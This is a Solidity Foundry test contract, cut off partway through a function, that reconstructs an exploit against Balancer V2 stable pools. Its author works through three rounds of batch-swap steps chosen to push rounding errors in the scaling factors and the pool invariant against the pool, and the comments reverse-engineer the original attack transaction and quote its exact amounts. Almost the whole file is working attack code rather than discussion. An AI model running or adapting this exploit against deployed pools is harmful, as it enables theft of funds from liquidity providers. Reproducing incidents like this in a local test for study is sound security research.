// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import { Test, console } from "forge-std/Test.sol";
// import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { IAsset } from "@balancer-labs/v2-interfaces/contracts/vault/IAsset.sol";
import "@balancer-labs/v2-interfaces/contracts/vault/IVault.sol";
import "@balancer-labs/v2-solidity-utils/contracts/helpers/ScalingHelpers.sol";
import "@balancer-labs/v2-solidity-utils/contracts/math/FixedPoint.sol";
import "@balancer-labs/pool-stable/contracts/StableMath.sol";
import "@balancer-labs/v2-interfaces/contracts/solidity-utils/helpers/BalancerErrors.sol";
import "@balancer-labs/v2-interfaces/contracts/standalone-utils/IProtocolFeePercentagesProvider.sol";
import "@balancer-labs/v2-pool-utils/contracts/external-fees/ExternalFees.sol";
import { BalancerAttackerTwo } from "./BalancerAttackerTwo.sol";

interface IBalancerPool {
    function getScalingFactors() external view returns (uint256[] memory);
    function updateTokenRateCache(IERC20 token) external;
    function getAmplificationParameter() external view returns (uint256, bool, uint256);
    function totalSupply() external view returns (uint256);
    function getActualSupply() external view returns (uint256);
    function getPoolId() external view returns (bytes32);
    function getBptIndex() external view returns (uint256);
    function getRateProviders() external view returns (address[] memory);
    function getSwapFeePercentage() external view returns (uint256);
    function getRate() external view returns (uint256);
    function getLastJoinExitData() external view returns (uint256, uint256);
    function getProtocolFeePercentageCache(uint256 feeType) external view returns (uint256);
}

struct SwapContext {
    uint256[] balances;
    IERC20[] tokens;
    uint256[] sF;
    uint256 numSwaps;
    uint256 targetBalance;
    uint256 trickIndex;
    uint256 nonTrickIndex;
    uint256 bptIndex;
    uint256 trickAmt;
    uint256 currentAmp;
    uint256 swapFeePercent;
    bytes32 poolId;
    address poolAddress;
}

//forge test --match-path test/Balancer/BalancerHack.t.sol -vvvv > forge_output.log 2>&1
contract BalancerAttack {
    using FixedPoint for uint256;
    
    // address balancerV2 = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address balancerV2;
    uint256 actualSupply;
    address pool;
    address[]  rateProviders;
    int256[] balanceDeltas;

    constructor(
        address _balancerV2, // for customPool testing
        address pool1,
        uint256 targetBalance1,
        uint256 numSwaps1,
        address pool2,
        uint256 targetBalance2,
        uint256 numSwaps2
    ) {
        balancerV2 = _balancerV2;
        BalancerAttackerTwo balancerHelper = new BalancerAttackerTwo();

        pool = pool1;

        balanceDeltas = new int256[](3);

        start(pool, targetBalance1, numSwaps1, balancerHelper);

        // start(pool2, targetBalance2, numSwaps2, balancerHelper);
        
        console.log('Deployed attacker contract at:', address(this));
    }

    function start(address pool, uint256 targetBalance, uint256 numSwaps, BalancerAttackerTwo balancerHelper) internal {
        console.log('Start.');

        bytes32 poolId = IBalancerPool(pool).getPoolId();
        uint256 bptIndex = IBalancerPool(pool).getBptIndex(); 
        (IERC20[] memory tokens, uint256[] memory startingBalances, uint256 lastChangeBlock) = IVault(balancerV2).getPoolTokens(poolId);
        IAsset[] memory assets = new IAsset[](tokens.length);
        for (uint i = 0; i < tokens.length; i++) {
            console.log(address(tokens[i]));
            tokens[i].approve(balancerV2, type(uint256).max);
            assets[i] = IAsset(address(tokens[i]));
            // console.log('Starting Balance:', startingBalances[i]);
        }

        uint256[] memory sF = IBalancerPool(pool).getScalingFactors();
        for (uint i =0; i< sF.length; i++) {
            console.log('sF:', sF[i]);
        }

        rateProviders = IBalancerPool(pool).getRateProviders();

        for (uint i =0; i< rateProviders.length; i++) {
            if (rateProviders[i] != address(0)) {
                IBalancerPool(pool).updateTokenRateCache(tokens[i]); 
            }
        }

        uint256[] memory sF_after = IBalancerPool(pool).getScalingFactors();

        // Initiated w/ dummy values. Didn't want to leave Index's as 0 as that's a valid index.
        uint256 trickIndex = 69; 
        uint256 trickRate;
        uint256 nonTrickIndex = 67;


        for (uint i =0; i< sF.length; i++) { // from what I can tell from other transactions, if there are two sF's larger than 1e18, the trickIndex is the LARGER of the two
            if (sF[i] > trickRate) { 
                trickIndex = i;         
                trickRate = sF[i];      
            }
        }

        console.log('TrickIndex:', trickIndex);
        console.log('TrickRate:', trickRate); // Although they log this rate, the rate we use in the calculation is the "sF_after"

        (uint256 currentAmp,,) = IBalancerPool(pool).getAmplificationParameter();

        for (uint i =0; i< tokens.length; i++) {
            if (i != trickIndex && i != bptIndex) {
                nonTrickIndex = i;
            }
        }

        console.log('NonTrickIndex:', nonTrickIndex); // not sure if theres a reason why the amp is called in between the trickIndex and nonTrickIndex. Am I missing something here?
        console.log('currentAmp:', currentAmp);

        uint256 swapFeePercent = IBalancerPool(pool).getSwapFeePercentage();
        console.log('swapFeePercent:', swapFeePercent);

        uint256 rate = IBalancerPool(pool).getRate();
        console.log('Rate:', rate);

        (,uint256[] memory balances,) = IVault(balancerV2).getPoolTokens(poolId); // I think this was called a second time to assign a new balances array that will end up getting mutated, but keep the starting Balances array to log for comparison later

        actualSupply = IBalancerPool(pool).getActualSupply();
        console.log('actual Supply:', actualSupply);

        uint256 tS = _upscale(actualSupply, 1003e15); // hahaha I honestly still have ZERO clue. I swear this is "trick Supply" and the hacker is tricking us. I can't figure out where it's even used.
        console.log('tS:', tS);
        /** I think I figured it out. FINALLY. It's a bit hard to explain here but basically I actually think the above x1.003 might actually be correct. For the several other transactions I checked, the ratio is almost all dead on 1.003
        * What's happening here (I think) is we are essentially doing a simple overestimation of the actualSupply, which in turn over estimates our bptOwed after the round1 swaps, since in that round we swap almost all the actualSupply of BPT into the other two tokens of the pool.
        * In Round 3, we swap in increments of 1e3 (starting at 1e4) up to the scale of tS (tS meaning "trick supply" I guess), but NOT over. so say, if tS ~= 5e21, we swap 1e4, 1e7, etc, up to 1e19.
        * THEN, to calculate those last two odd, super specific swap Amounts in round 3, we take the tS (the overestimated amountIn) subtract ONLY the largest of these increment swaps (which in turn underestimates how much we'll have swapped out to this point),
        * then we split the result in half to get the amountOut's of the last two swaps. This is all just a fairly simple and consistent way to ensure we always have a positive internal balance of BPT and don't owe anything at the end of the Tx. Also for the last two swaps, I suppose it just splits the 'cost' between the two tokens.
        * So for this PoC, the first exploit transaction, which is the one that most people know of, the example for the first pool is tS: 11882638644986383885507 - 10000000000000000000000 = 1882638644986383885507 / 2 = 941319322493191942753
        * and the second Pool: 6846019253517852539419 - 10000000000000000000 = 6836019253517852539419 / 2 = 3418009626758926269710
        * Also sidenote: we round up the final division (again one last overestimate of how much BPT to swap out) so for pool 2, the calc actually results in 3418009626758926269709.5 -> 3418009626758926269710
        */
        uint256 trickAmt = 1e18 / (trickRate - 1e18); // Honestly I got this from an exploit anaylsis. I guess the 1e18 is actually the sF so we're converting to the token difference so like x(rateX) = y(rateY), and since rateY =1 and y is also 1, the delta is rateX -1 so x = 1/(rateX-1) (1 as in 1e18)
        console.log('trickAmt:', trickAmt);
        

        SwapContext memory sC = SwapContext({ // This struct is to avoid stack too deep errors
            balances: balances,
            tokens: tokens,
            sF: sF_after,
            numSwaps: numSwaps, // not needed for Round1 but needed for Round2
            targetBalance: targetBalance,
            trickIndex: trickIndex,
            nonTrickIndex: nonTrickIndex,
            bptIndex: bptIndex,
            trickAmt: trickAmt,
            currentAmp: currentAmp,
            swapFeePercent: swapFeePercent,
            poolId: poolId,
            poolAddress: pool
        });
    

        doBatch(startingBalances, sC, assets, tS, balancerHelper);        

        end(sC, rate);
        
    }

    function end(SwapContext memory sC, uint256 rate) internal {

        (,uint256[] memory finalBalances,) = IVault(balancerV2).getPoolTokens(sC.poolId);
        for (uint i =0; i< finalBalances.length; i++) {
            console.log('Final Balance:', i, ':', finalBalances[i]);
        }
        console.log('poolRate0:', rate);
        rate = IBalancerPool(sC.poolAddress).getRate();
        console.log('poolRate1:', rate);        
    }

    function doBatch(
        uint256[] memory balances,
        SwapContext memory sC,
        IAsset[] memory assets,
        uint256 tS,
        BalancerAttackerTwo balancerHelper
    ) internal {

        IVault.BatchSwapStep[] memory amts1 = generateAmts1(sC);
        
        // sC.balances = newBalances;

        console.log('Done with amts1');

        IVault.BatchSwapStep[] memory amts2 = generateAmts2(sC, balancerHelper);
        // console.log('Done with amts2');

        IVault.BatchSwapStep[] memory amts3 = generateAmts3(sC, tS);
        

        console.log('Doing Batch');

        uint256 finalSize = amts1.length + amts2.length + amts3.length;
        IVault.BatchSwapStep[] memory allSwaps = new IVault.BatchSwapStep[](finalSize);
        uint256 k = 0;
        for (uint i = 0; i < amts1.length; i++) {
            allSwaps[k++] = amts1[i];
        }
        for (uint i = 0; i < amts2.length; i++) {
            allSwaps[k++] = amts2[i];
        }
        for (uint i = 0; i < amts3.length; i++) {
            allSwaps[k++] = amts3[i];
        }

        IVault.FundManagement memory funds = IVault.FundManagement({
            sender: address(this),
            fromInternalBalance: true,
            recipient: payable(address(this)),
            toInternalBalance: true
        });

        int256[] memory limits = new int256[](3);
        limits[0] = type(int256).max; // token 0
        limits[1] = type(int256).max; // token 1
        limits[2] = type(int256).max; // token 2

        uint256 deadline = block.timestamp + 20;
        
        int256[] memory results = IVault(balancerV2).batchSwap(
            IVault.SwapKind.GIVEN_OUT,
            allSwaps,
            assets,
            funds,
            limits,
            deadline
        );
        
        for (uint i =0; i< results.length; i++) {
            console.log('startBalancesi', balances[i]);
            console.log('Asset Deltasi:', results[i]);
        }

        console.log('Ending invariant');
    }

    function generateAmts3(SwapContext memory sC, uint256 tS) internal returns(IVault.BatchSwapStep[] memory) {
        uint256 length = 9; // Looking at various Tx's im fairly sure this is hardcoded as 9
        IVault.BatchSwapStep[] memory swapsRound3 = new IVault.BatchSwapStep[](length);
        console.log('--- Generating Amts3 --------------------------------------------------------');

        uint256 amountOut = 10_000; // This is consistent across all tx's so I'm fairly sure its just hardcoded as well

        uint256 protocolFeePercentageCache = IBalancerPool(pool).getProtocolFeePercentageCache(ProtocolFeeType.SWAP);

        uint256 lastPostJoinExitInvariant = 137893; // from round1 swaps.. I'll do a global variable to keep track later
        uint256 sumIn;

        int256[] memory sums = new int256[](3);
        // First 7 swaps alternate between nonTrickIndex and trickIndex
        for (uint i = 0; i < length - 2; i++) {
            // for (uint j =0; j< sC.balances.length; j++) {
            //     console.log('Start Balances[%d]: %s', j, sC.balances[j]);
            // }
            uint256 indexIn = (i % 2 == 0) ? sC.nonTrickIndex : sC.trickIndex;
            // uint256 indexIn = ( i % 2 == 0) ? sC.trickIndex : sC.nonTrickIndex;
            swapsRound3[i] = IVault.BatchSwapStep({
                poolId: sC.poolId,
                assetInIndex: indexIn,
                assetOutIndex: sC.bptIndex,
                amount: amountOut,
                userData: ""
            });
            (uint256 amountIn, uint256 _lastPostJoinExitInvariant) = _swapExactBptOutForTokenIn(sC, amountOut, indexIn, protocolFeePercentageCache, lastPostJoinExitInvariant);
            lastPostJoinExitInvariant = _lastPostJoinExitInvariant;
            console.log('-----------------------------------------------------------------------');
            console.log('Amount In:', amountIn);
            console.log('Amount Out: ', amountOut);
            tS -= amountOut;
            // console.log('IndexIn:', indexIn);
            sC.balances[indexIn] += amountIn;
            sC.balances[sC.bptIndex] -= amountOut;
            sums[indexIn] += int256(amountIn);
            sums[sC.bptIndex] -= int256(amountOut);
            balanceDeltas[indexIn] -= int256(amountIn);
            balanceDeltas[sC.bptIndex] += int256(amountOut);
            // for (uint j =0; j< sC.balances.length; j++) {
            //     console.log('Updated Balances[%d]: %s', j, sC.balances[j]);
            // }
            sumIn+= amountIn;
            amountOut *= 1e3;
            // revert();
        }
        // console.log('Total Sum In:', sumIn);
        console.log('Remaining tS:', tS);
        for (uint j =0; j< balanceDeltas.length; j++) {
            console.log('Balance Deltas before last two swaps:', balanceDeltas[j]);
        }
        


        // Last two swaps split the remaining tS
        // uint256 halfTS = tS / 2;
        // uint256 halfTS = 1104318795138812002768;
        // amountOut = 1104318795138812002768;
        amountOut = 941319322493191942754;
        for (uint i = length - 2; i < length; i++) {
            uint256 indexIn = (i % 2 == 0) ? sC.nonTrickIndex : sC.trickIndex;
            swapsRound3[i] = IVault.BatchSwapStep({
                poolId: sC.poolId,
                assetInIndex: indexIn,
                assetOutIndex: sC.bptIndex,
                amount: amountOut,
                userData: ""
            });
            (uint256 amountIn, uint256 _lastPostJoinExitInvariant) = _swapExactBptOutForTokenIn(sC, amountOut, indexIn, protocolFeePercentageCache, lastPostJoinExitInvariant);
            lastPostJoinExitInvariant = _lastPostJoinExitInvariant;
            console.log('-----------------------------------------------------------------------');
            console.log('Amount In:', amountIn);
            console.log('Amount Out: ', amountOut);
            // tS -= amountOut;
            // console.log('IndexIn:', indexIn);
            sC.balances[indexIn] += amountIn;
            sC.balances[sC.bptIndex] -= amountOut;
            sumIn+= amountIn;
            sums[indexIn] += int256(amountIn);
            sums[sC.bptIndex] -= int256(amountOut);
            balanceDeltas[indexIn] -= int256(amountIn);
            balanceDeltas[sC.bptIndex] += int256(amountOut);
        }       
        console.log('--- Finished Generating Amts3 ---');
        console.log('Total Sum In Final:', sumIn);
        for (uint j =0; j< sC.balances.length; j++) {
            console.log('Final Balances: %s', sC.balances[j]);
            console.log('Balance Deltas:', balanceDeltas[j]);
        }
        for (uint j =0; j< sums.length; j++) {
            console.log('Sums:', sums[j]);
        }
        // revert();
        return swapsRound3;
        
    }

    function _swapExactBptOutForTokenIn(
        SwapContext memory sC,
        // uint256 indexIn,
        // uint256 indexOut,
        // uint256 amountOut,
        uint256 bptOut,
        // uint256[] memory balances,
        uint256 registeredIndexIn,
        // uint256 currentAmp,
        // uint256 preJoinExitInvariant,
        uint256 protocolFeePercentageCache,
        uint256 lastPostJoinExitInvariant
    ) internal returns (uint256, uint256) {
        // console.log('-- INSIDE BalancerAttack._swapTokenforBPTOut --');
        uint256 indexIn = _skipBptIndex(registeredIndexIn, sC.bptIndex);

        uint256[] memory registeredBalances = copyUintArray(sC.balances);
        // for (uint i =0; i< registeredBalances.length; i++) {
        //     console.log('Registered Balances[%d]: %s', i, registeredBalances[i]);
        // }

        _upscaleArray(registeredBalances, sC.sF);
        // for (uint i =0; i< registeredBalances.length; i++) {
        //     console.log('Upscaled Registered Balances[%d]: %s', i, registeredBalances[i]);
        // }
        
        uint256 amount = _upscale(bptOut, sC.sF[sC.bptIndex]); // Not necessary as I beleive BPT wouldn't ever have a scaling factor
        // console.log('bptOut:', amount);

        uint256[] memory balances = _dropBptItem(registeredBalances, sC.bptIndex);
        // for (uint i =0; i< balances.length; i++) {
        //     console.log('Balances[%d]: %s', i, balances[i]);
        // }
        // console.log('indexIn:', indexIn);
        // console.log('currentAmp:', sC.currentAmp);
        // console.log('actualSupply:', actualSupply);

        uint256 preJoinExitInvariant = StableMath._calculateInvariant(
            sC.currentAmp,
            balances
        );
        // console.log('preJoinExitInvariant:', preJoinExitInvariant);

        ///////////////////////////////////_payProtocolFeesBeforeJoinExit <- maybe its own function
        (
            uint256 expectedProtocolOwnershipPercentage,
            uint256 currentInvariantWithLastJoinExitAmp
        ) = _getProtocolPoolOwnershipPercentage(sC, balances, sC.currentAmp, lastPostJoinExitInvariant, protocolFeePercentageCache);
        // console.log('expectedProtocolOwnershipPercentage:', expectedProtocolOwnershipPercentage);
        // console.log('currentInvariantWithLastJoinExitAmp:', currentInvariantWithLastJoinExitAmp);

        uint256 protocolFeeAmount = ExternalFees.bptForPoolOwnershipPercentage(
            actualSupply,
            expectedProtocolOwnershipPercentage
        );
        // console.log('protocolFeeAmount:', protocolFeeAmount);
        if (protocolFeeAmount > 0) {
            actualSupply += protocolFeeAmount;
        }        
        ///////////////////////////////////////////////////////
        uint256 amountIn = StableMath._calcTokenInGivenExactBptOut(
            sC.currentAmp,
            balances,
            indexIn,
            bptOut,
            actualSupply,
            preJoinExitInvariant,
            sC.swapFeePercent
        );
        // console.log('amountIn:', amountIn);

        balances[indexIn] = balances[indexIn] + amountIn;
        // for (uint i =0; i< balances.length; i++) {
        //     console.log('Balances after join[%d]: %s', i, balances[i]);
        // }

        uint256 postJoinExitSupply = actualSupply + bptOut;
        // console.log('postJoinExitSupply:', postJoinExitSupply);
        lastPostJoinExitInvariant = _updateInvariantAfterJoinExit(sC.currentAmp, balances, preJoinExitInvariant, postJoinExitSupply, protocolFeePercentageCache);
        // revert();

        return (_downscaleUp(amountIn, sC.sF[registeredIndexIn]), lastPostJoinExitInvariant); // Thus creates a lot of rounding issues actually
        
    }

    function _getProtocolPoolOwnershipPercentage(
        SwapContext memory sC,
        uint256[] memory balances,
        uint256 lastJoinExitAmp,
        uint256 lastPostJoinExitInvariant,
        uint256 protocolFeePercentageCache
    ) internal view returns (uint256, uint256) {
    //    console.log ('--- balancerAttack._getProtocolPoolOwnershipPercentage ---');

    //    for (uint i =0; i< balances.length; i++) {
    //         console.log('Balances[%d]: %s', i, balances[i]);
    //     }
    //     console.log('lastJoinExitAmp: %s', lastJoinExitAmp);
    //     console.log('lastPostJoinExitInvariant: %s', lastPostJoinExitInvariant);

        (
            uint256 swapFeeGrowthInvariant,
            uint256 totalNonExemptGrowthInvariant,
            uint256 totalGrowthInvariant
        ) = _getGrowthInvariants(balances, lastJoinExitAmp, sC);
            // console.log('swapFeeGrowthInvariant: %s', swapFeeGrowthInvariant);
            // console.log('totalNonExemptGrowthInvariant: %s', totalNonExemptGrowthInvariant);
            // console.log('totalGrowthInvariant: %s', totalGrowthInvariant);

        uint256 swapFeeGrowthInvariantDelta = (swapFeeGrowthInvariant > lastPostJoinExitInvariant)
            ? swapFeeGrowthInvariant - lastPostJoinExitInvariant
            : 0;
        // console.log('swapFeeGrowthInvariantDelta: %s', swapFeeGrowthInvariantDelta);
        uint256 nonExemptYieldGrowthInvariantDelta = (totalNonExemptGrowthInvariant > swapFeeGrowthInvariant)
            ? totalNonExemptGrowthInvariant - swapFeeGrowthInvariant
            : 0;
        // console.log('nonExemptYieldGrowthInvariantDelta: %s', nonExemptYieldGrowthInvariantDelta);
        uint256 protocolSwapFeePercentage = swapFeeGrowthInvariantDelta.divDown(totalGrowthInvariant).mulDown(
            protocolFeePercentageCache
        );
        // console.log('protocolSwapFeePercentage: %s', protocolSwapFeePercentage);
        uint256 protocolYieldPercentage = nonExemptYieldGrowthInvariantDelta.divDown(totalGrowthInvariant).mulDown(
            protocolFeePercentageCache
        );
        return (protocolSwapFeePercentage + protocolYieldPercentage, totalGrowthInvariant);
    }

    function _getGrowthInvariants(uint256[] memory balances, uint256 lastJoinExitAmp, SwapContext memory sC)
        internal
        view
        returns (
            uint256 swapFeeGrowthInvariant,
            uint256 totalNonExemptGrowthInvariant,
            uint256 totalGrowthInvariant
        )
    {
        // console.log('--- balancerAttack._getGrowthInvariants ProtocolFees.sol---');
        // We always calculate the swap fee growth invariant, since we cannot easily know whether swap fees have
        // accumulated or not.

        swapFeeGrowthInvariant = StableMath._calculateInvariant(
            lastJoinExitAmp,
            _getAdjustedBalances(balances, true, sC) // Adjust all balances
        );

        // no tokens exempt case to start
        totalNonExemptGrowthInvariant = StableMath._calculateInvariant(lastJoinExitAmp, balances);
        // console.log('totalNonExemptGrowthInvariant (no tokens exempt): %s', totalNonExemptGrowthInvariant);
        totalGrowthInvariant = totalNonExemptGrowthInvariant;
    }

    function _getAdjustedBalances(uint256[] memory balances, bool ignoreExemptFlags, SwapContext memory sC)
        internal
        view
        returns (uint256[] memory)
    {
            // just adjust em
        // uint256 totalTokensWithoutBpt = balances.length;
        // uint256[] memory adjustedBalances = new uint256[](totalTokensWithoutBpt);

        // for (uint256 i = 0; i < totalTokensWithoutBpt; ++i) {
        //     uint256 skipBptIndex = i >= sC.bptIndex ? i + 1 : i;
        //     adjustedBalances[i] = _isTokenExemptFromYieldProtocolFee(skipBptIndex) ||
        //         (ignoreExemptFlags && _hasRateProvider(skipBptIndex))
        //         ? _adjustedBalance(balances[i], _tokenRateCaches[skipBptIndex])
        //         : balances[i];
        // }

        // return adjustedBalances;
        return balances; // placeholder to avoid errors
    }


    /*
     * If you sum up the amountOut's for each token in this function, so for example: 4922356564867078789521, 6851581236039298693900,
     * You'll see that that each are equal to the starting balances of each token in the pool (minus the targetBalance's)
     */
    function generateAmts1(SwapContext memory sC) internal returns(IVault.BatchSwapStep[] memory) {
        uint256 guessLength = 150; // arbitrary length as we determine actual length after we reach target balances
        IVault.BatchSwapStep[] memory swapsRound1 = new IVault.BatchSwapStep[](guessLength);
        // console.log('-- INSIDE generateAmts1 --');

        /**
         * @dev this feepercentageCache is the biggest liberty I've taken compared to the real Tx as they do not call this.
         * I'm assuming they hardcode it with the 5e17 and/or target pools with that value, (or most/all V2 pools just use this same val)
         */
        uint256 protocolFeePercentageCache = IBalancerPool(pool).getProtocolFeePercentageCache(ProtocolFeeType.SWAP); // 2 for swap fees
        // console.log('protocolFeePercentageCache:', protocolFeePercentageCache);

        // uint256 startingBPTBal=sC.balances[sC.bptIndex];
        // console.log('Starting BPT Balance:', startingBPTBal);

        // uint256[] memory balances = copyUintArray(sC.balances);
        
        uint256 amountOut;
        uint256 swapCount;
        

        uint i =0;

        uint256 startingBPTBal = sC.balances[sC.bptIndex];
        uint256 sum;
        int256[] memory sums = new int256[](3);

        // // _swapwithBPTforTokenOut(sC, 1, 0, 4873132999218408001625);
        // console.log('AFTER TEST SWAPWITHBPTFORTOKENOUT');
        // for (uint j =0; j< sC.balances.length; j++) {
        //     console.log('Balance:', j, ':', sC.balances[j]);
        // }
        // console.log ("STARTING ROUND 1 SWAPS");

        while (sC.balances[sC.nonTrickIndex] != sC.targetBalance && sC.balances[sC.trickIndex] != sC.targetBalance ) {
            // console.log(' --- ROUND ', i, ' --- ');
            // console.log('BPT Bal: ', sC.balances[sC.bptIndex]);

            if (sC.balances[sC.nonTrickIndex] > sC.targetBalance) {

                amountOut = _upscale(sC.balances[sC.nonTrickIndex]-sC.targetBalance, 99e16);
                // console.log('Calculated AmountOut for Non-TrickIndex:', amountOut);

                if (amountOut < 100 ) {
                    amountOut+=1; // I might just be cheating here but hey it isn't stupid if it works
                }               

                swapsRound1[i*2] = IVault.BatchSwapStep({
                    poolId: sC.poolId,
                    assetInIndex: sC.bptIndex,
                    assetOutIndex: sC.nonTrickIndex,
                    amount: amountOut,
                    userData: ""
                }); 
                // for (uint j = 0; j < sC.balances.length; j++) {
                //     console.log('Balances:', j, ':', sC.balances[j]);
                // }
                uint256 bptamountIn = _swapwithBPTforTokenOut(sC, sC.bptIndex, sC.nonTrickIndex, amountOut, protocolFeePercentageCache);
                // for (uint j = 0; j < sC.balances.length; j++) {
                //     console.log('Balances:', j, ':', sC.balances[j]);
                // }
                // console.log("Non-Trick Index calculated BPT in:", bptamountIn);
                // console.log("Trick Index calculated BPT in:", bptamountIn);
                // console.log('BptIndex Balance before adding:', sC.balances[sC.bptIndex]);
                sC.balances[sC.bptIndex] += bptamountIn;
                sums[sC.bptIndex] += int256(bptamountIn);
                sum+=bptamountIn;
                // console.log('BptIndex Balance after adding:', sC.balances[sC.bptIndex]);
                // console.log('Non-Trick Index Balance before subtracting:', sC.balances[sC.nonTrickIndex]);
                sC.balances[sC.nonTrickIndex] -= amountOut;
                sums[sC.nonTrickIndex] -= int256(amountOut);
                // console.log('Non-Trick Index Balance after subtracting:', sC.balances[sC.nonTrickIndex]);
                // for (uint j = 0; j < sC.balances.length; j++) {
                //     console.log('Balances:', j, ':', sC.balances[j]);
                // }
                // console.log('test');
                balanceDeltas[sC.bptIndex] -= int256(bptamountIn);
                balanceDeltas[sC.nonTrickIndex] += int256(amountOut);
                console.log('-----------------------------------------------------------------------');
                console.log('bpt amount in:', bptamountIn);
                console.log('amountOut:', amountOut);
                
                swapCount +=1;
                // console.log('BPT Bal: ', sC.balances[sC.bptIndex]); 
            }
            // console.log(' TEST');
            if (sC.balances[sC.trickIndex] > sC.targetBalance) {
                // console.log('TEST2');
                
                amountOut = _upscale(sC.balances[sC.trickIndex]-sC.targetBalance, 99e16); // 99%
                // console.log('Calculated AmountOut for TrickIndex:', amountOut);
                
                
                if (amountOut < 100 ) {
                    amountOut+=1; // Again I might be cheating here but it works so...
                }
                
                // console.log('AmountOut:', amountOut);

                // sC.balances[sC.trickIndex] -= amountOut;
            
                swapsRound1[i*2+1] = IVault.BatchSwapStep({
                    poolId: sC.poolId,
                    assetInIndex: sC.bptIndex,
                    assetOutIndex: sC.trickIndex,
                    amount: amountOut,
                    userData: ""
                });
                // for (uint j = 0; j < sC.balances.length; j++) {
                //     console.log('Balances:', j, ':', sC.balances[j]);
                // }
                uint256 bptamountIn = _swapwithBPTforTokenOut(sC, sC.bptIndex, sC.trickIndex, amountOut, protocolFeePercentageCache);
                // console.log('TEst3');
                // for (uint j = 0; j < sC.balances.length; j++) {
                //     console.log('Balances:', j, ':', sC.balances[j]);
                // }
                // console.log("Trick Index calculated BPT in:", bptamountIn);
                // console.log('BptIndex Balance before adding:', sC.balances[sC.bptIndex]);
                console.log('-----------------------------------------------------------------------');
                console.log('bpt amount in:', bptamountIn);
                console.log('amountOut:', amountOut);
                sC.balances[sC.bptIndex] += bptamountIn;
                sum+=bptamountIn;
                sums[sC.bptIndex] += int256(bptamountIn);
                sums[sC.trickIndex] -= int256(amountOut);
                // console.log('BptIndex Balance after adding:', sC.balances[sC.bptIndex]);
                // console.log('Trick Index Balance before subtracting:', sC.balances[sC.trickIndex]);
                sC.balances[sC.trickIndex] -= amountOut;
                // console.log('Trick Index Balance after subtracting:', sC.balances[sC.trickIndex]);
                swapCount +=1;
                // for (uint j = 0; j < sC.balances.length; j++) {
                //     console.log('Balances:', j, ':', sC.balances[j]);
                // }
                // console.log('BPT Bal: ', sC.balances[sC.bptIndex]); 
                balanceDeltas[sC.bptIndex] -= int256(bptamountIn);
                balanceDeltas[sC.trickIndex] += int256(amountOut);
            }

            i++;
            // for (uint j =0; j< balances.length; j++) {
            //     console.log('Balance:', j, ':', balances[j]);
            // }
        }
        console.log(' --- DONE WITH ROUND 1 AMTS-------------------------------------------------- ');
        // console.log('Sum: ', sum);
        // console.log('Ending BPT Bal: ', sC.balances[sC.bptIndex]);
        for (uint j =0; j< sums.length; j++) {
            // console.log('Sums:', sums[j]);
            console.log('Balance Deltas:', balanceDeltas[j]);
        }
        
        // for (uint j =0; j< sC.balances.length; j++) {
        //     console.log('Final Balance:', j, ':', sC.balances[j]);
        // }
        // console.log(' BPT Bal diff: ', sC.balances[sC.bptIndex] - startingBPTBal);

        //Not really sure a way around this
        IVault.BatchSwapStep[] memory swapsTrimmed = new IVault.BatchSwapStep[]((swapCount));
        for (uint j =0; j < swapCount; j++) {
            swapsTrimmed[j] = swapsRound1[j];
        }
        
        // console.log('Round 1 Sum1:', sum1);
        // console.log('Round 1 Sum2:', sum2);
        // console.log('Round 1Sum:', sum);
        
        return swapsTrimmed;

    }  

    function copyUintArray(uint256[] memory arr) internal pure returns (uint256[] memory) {
        uint256[] memory copy = new uint256[](arr.length);
        for (uint256 i = 0; i < arr.length; i++) {
            copy[i] = arr[i];
        }
        return copy;
    }

    function _updateInvariantAfterJoinExit(
        // SwapContext memory sC,
        uint256 currentAmp,
        uint256[] memory balances,
        uint256 preJoinExitInvariant,
        uint256 postJoinExitSupply,
        uint256 protocolFeePercentageCache
    ) internal returns (uint256) {
        // console.log('-- INSIDE BalancerAttack._updateInvariantAfterJoinExit --');
        //  uint256 postJoinExitSupply = actualSupply.sub(bptamountIn);
        // for (uint i = 0; i < balances.length; i++) {
        //     console.log('balances[%d]:', i, balances[i]);
        // }
        // console.log('BPT amount in before downscale:', bptamountIn);
        // console.log('preJoin Exit Invariant:', preJoinExitInvariant);
        uint256 preJoinExitSupply = actualSupply;
        // for (uint256 i = 0; i < balances.length; i++) {
        //     console.log('balances[%d]: %s', i, balances[i]);
        // }
        // console.log('preJoin Exit Invariant: %s', preJoinExitInvariant);
        // console.log('preJoinExitSupply: %s', preJoinExitSupply);
        // console.log('postJoinExitSupply: %s', postJoinExitSupply);
        // console.log('preJoinExitSupply:', preJoinExitSupply);

        // console.log('postJoinExitSupply:', postJoinExitSupply);

        //I gotta update/mutate the balances= which I think I can do honestly
        //or I can do it afterwards (in generateamts1 through its own function which may make more sense
        // console.log('currentAmp:', currentAmp);
        uint256 postJoinExitInvariant = StableMath._calculateInvariant(currentAmp, balances);
        // console.log('postJoinExitInvariant:', postJoinExitInvariant);
        
        // console.log('postJoinExitSupply:', postJoinExitSupply);
        // console.log('preJoinExitInvariant:', preJoinExitInvariant);
        // console.log('postJoinExitInvariant:', postJoinExitInvariant);
        // console.log('postJoinExitInvariant: ', postJoinExitInvariant);

       

        uint256 supplyGrowthRatio = postJoinExitSupply.divDown(preJoinExitSupply);
        uint256 feelessInvariant = preJoinExitInvariant.mulDown(supplyGrowthRatio);
        // console.log('supplyGrowthRatio:', supplyGrowthRatio);
        // console.log('feelessInvariant:', feelessInvariant);

        if (postJoinExitInvariant > feelessInvariant) { //if condition will pretty much always be true but keeping to maintain same logic
            uint256 invariantDeltaFromFees = postJoinExitInvariant - feelessInvariant;
            // console.log('invariantDeltaFromFees:', invariantDeltaFromFees);
            uint256 protocolOwnershipPercentage = Math.divDown(
                Math.mul(invariantDeltaFromFees, protocolFeePercentageCache),
                postJoinExitInvariant
            );
             if (protocolOwnershipPercentage > 0) {
                // console.log ('protocolOwnershipPercentage: %s', protocolOwnershipPercentage);
                uint256 protocolFeeAmount = ExternalFees.bptForPoolOwnershipPercentage(
                    postJoinExitSupply,
                    protocolOwnershipPercentage
                );
                actualSupply = postJoinExitSupply + protocolFeeAmount;
                // console.log('Protocol Fee Amount:', protocolFeeAmount);
                // console.log('New Actual Supply:', actualSupply);
             }

        }

        return postJoinExitInvariant;

    }

    function _swapwithBPTforTokenOut(
        SwapContext memory sC,
        uint256 indexIn,
        uint256 indexOut,
        uint256 amountOut,
        uint256 protocolFeePercentageCache
    ) internal returns (uint256) {
        // console.log('-- INSIDE BalancerAttack._swapwithBPTforTokenOut --');

